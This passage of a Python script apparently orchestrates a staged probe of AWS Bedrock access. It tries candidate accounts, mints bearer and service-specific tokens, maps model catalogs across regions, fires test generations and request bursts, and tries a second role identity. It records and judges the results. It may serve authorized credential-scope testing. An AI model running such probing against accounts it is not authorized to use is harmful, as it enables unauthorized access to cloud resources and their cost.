                rec = op_smoke(c, "cand:" + c["acct"])
                STATE["s05"].append(rec)
                if rec.get("ok"):
                    sel = c
                    break
        if sel is None:
            STATE["verdict_hint"] = STATE["verdict_hint"] or "NO_OP200"
        else:
            # S1a token-gen
            tg_rec, tg_tok = token_gen(sel)
            STATE["s1"]["token_gen"] = tg_rec
            arn = ""
            for r in STATE["s0"]:
                if r.get("acct") == sel["acct"]:
                    arn = r.get("arn") or ""
            # S1b SSC
            ssc_rec, ssc_tok = mint_ssc(sel, arn)
            STATE["s1"]["ssc"] = ssc_rec
            # S1c propagation
            if ssc_tok:
                pr = models_call("us-east-1", ssc_tok, "ssc", sub="ssc_probe_t0")
                if pr.get("http") != 200:
                    time.sleep(240)
                    pr2 = models_call("us-east-1", ssc_tok, "ssc", sub="ssc_probe_t240")
                    if pr2.get("http") != 200:
                        ssc_tok = ""
            lanes = []
            if tg_tok:
                lanes.append(("tokengen", tg_tok))
            if ssc_tok:
                lanes.append(("ssc", ssc_tok))
            lmap = dict(lanes)
            # S2 catalog matrix
            for region in REGIONS:
                for lane, tok in lanes:
                    STATE["s2"].append(models_call(region, tok, lane))
            alive = sorted({m["lane"] for m in STATE["s2"]
                            if m.get("http") == 200 and (m.get("n") or 0) > 0})
            # S2D detail
            if alive:
                lane = "ssc" if "ssc" in alive else alive[0]
                STATE["s2d"] = [detail_call("us-east-1", lmap[lane], OPUS, lane),
                                detail_call("us-east-1", lmap[lane], FABLE, lane)]
            # S3 generation matrix
            for lane in alive:
                tok = lmap[lane]
                for model in (OPUS, FABLE):
                    for path in ("/anthropic/v1/messages", "/v1/chat/completions"):
                        tag = sha12(lane + model + path + utc() + str(random.random()))[:6]
                        nonce = "MANTLEOP-772718-" + lane.upper() + "-" + tag
                        STATE["s3"].append(gen_shot(tok, lane, model, path, nonce))
            # S4 SigV4 control
            STATE["s4"].append(sigv4_control(sel))
            # S4b bearer direct runtime
            if tg_tok:
                STATE["s4b"].append(runtime_bearer_shot(
                    tg_tok, "us-east-1", OPUS, "invoke", "invoke",
                    {"anthropic_version": "bedrock-2023-05-31", "max_tokens": 16,
                     "messages": [{"role": "user", "content": "Reply with just: OK"}]}))
                STATE["s4b"].append(runtime_bearer_shot(
                    tg_tok, "us-east-1", OPUS, "converse", "converse",
                    {"messages": [{"role": "user", "content": [{"text": "Reply with just: OK"}]}]}))
            # S5 if any generation 200
            ok_gens = [g for g in STATE["s3"] if g.get("http") == 200 and g.get("nonce_ok")]
            if ok_gens:
                win = ok_gens[0]
                STATE["s5"] = {"probe": s5_probe(lmap[win["lane"]], win["model"]),
                               "op_burst": op_burst(sel, 6, 2000)}
            # S6 bounded second identity
            STATE["s6"] = s6_roles(sel)
    except Exception as e:  # noqa: BLE001
        STATE["errors"].append(str(e)[:400])
    finally:
        try:
            STATE["verdict"] = judge_state(STATE)
        except Exception as e:  # noqa: BLE001
            STATE["verdict"] = {"verdict": "BLOCKED(device)", "sub": "judge_error:" + str(e)[:200]}
        STATE["finished"] = utc()
        dump("fires_state.json", STATE)
        print(json.dumps({"FIRE_DONE": True,
                          "verdict": STATE["verdict"].get("verdict"),
                          "sub": STATE["verdict"].get("sub"),
                          "takes": STATE["takes"]}, ensure_ascii=False))


def judge_cmd():
    st = json.load(open(os.path.join(OUT, "fires_state.json"), encoding="utf-8"))
    v = judge_state(st)
    dump("verdict.json", v)
    print(json.dumps({"verdict": v.get("verdict"), "sub": v.get("sub"),
                      "counts": v.get("counts")}, ensure_ascii=False))


def sum_cmd():
    ensure_out()
    try:
        st = json.load(open(os.path.join(OUT, "fires_state.json"), encoding="utf-8"))
    except Exception:
        print(json.dumps({"no_state": True}))
        return
    v = st.get("verdict") or {}
    print(json.dumps({"intent": INTENT, "verdict": v.get("verdict"), "sub": v.get("sub"),
                      "counts": v.get("counts"), "takes": st.get("takes"),
                      "finished": st.get("finished")}, ensure_ascii=False))


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "fire"
    if cmd == "preflight":
        preflight()
    elif cmd == "selftest":
        selftest()
    elif cmd == "fire":
        fire()
    elif cmd == "judge":
        judge_cmd()
    elif cmd == "sum":
        sum_cmd()
    else:
        raise SystemExit("unknown cmd " + cmd)
